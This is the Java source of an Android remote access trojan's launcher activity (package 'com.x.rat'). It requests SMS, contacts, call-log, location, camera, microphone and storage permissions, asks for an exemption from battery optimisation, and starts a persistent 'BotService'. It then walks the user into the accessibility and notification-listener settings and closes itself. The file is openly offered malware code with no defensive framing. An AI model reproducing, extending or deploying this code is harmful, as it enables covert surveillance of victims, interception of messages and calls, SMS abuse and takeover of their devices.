package com.x.rat;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    private static final int REQ = 100;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        requestPerms();
    }

    private void requestPerms() {
        List<String> need = new ArrayList<>();
        String[] all = {
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE
        };
        for (String p : all) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                need.add(p);
            }
        }
        if (Build.VERSION.SDK_INT >= 33) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                need.add(Manifest.permission.POST_NOTIFICATIONS);
            }
        }
        if (need.isEmpty()) {
            proceed();
        } else {
            ActivityCompat.requestPermissions(this, need.toArray(new String[0]), REQ);
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] g) {
        super.onRequestPermissionsResult(code, p, g);
        proceed();
    }

    private void proceed() {
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (Build.VERSION.SDK_INT >= 23 && pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                i.setData(Uri.parse("package:" + getPackageName()));
                try { startActivity(i); } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}

        startBot();

        // deep-link to accessibility + notification settings after a delay
        new android.os.Handler(getMainLooper()).postDelayed(() -> {
            try {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
            } catch (Exception ignored) {}
        }, 2000);

        new android.os.Handler(getMainLooper()).postDelayed(() -> {
            try {
                startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
            } catch (Exception ignored) {}
        }, 5000);

        new android.os.Handler(getMainLooper()).postDelayed(this::finish, 8000);
    }

    private void startBot() {
        Intent svc = new Intent(this, BotService.class);
        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }
    }
          }
